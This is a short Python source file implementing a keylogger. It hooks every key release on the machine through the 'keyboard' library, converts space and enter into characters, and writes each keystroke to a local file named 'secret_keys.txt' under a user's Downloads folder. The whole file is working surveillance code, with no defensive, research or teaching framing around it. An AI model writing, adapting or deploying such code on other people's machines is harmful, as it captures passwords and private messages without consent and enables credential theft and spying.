import keyboard

class Keylogger():
    def __init__(self, log_filename):
        self.f = open(log_filename,"w")

    def start_log(self):
        keyboard.on_release(callback=self.callback)
        keyboard.wait()

    def callback(self, event):
        button = event.name
        if button == "space":
            button = " "
        elif button == "enter":
            button = "\n"
        self.f.write(button)
        self.f.flush()

if __name__ == "__main__":
    Keylogger_obj = Keylogger("C:\\Users\\hyani\\Downloads\\secret_keys.txt")
    Keylogger_obj.start_log()
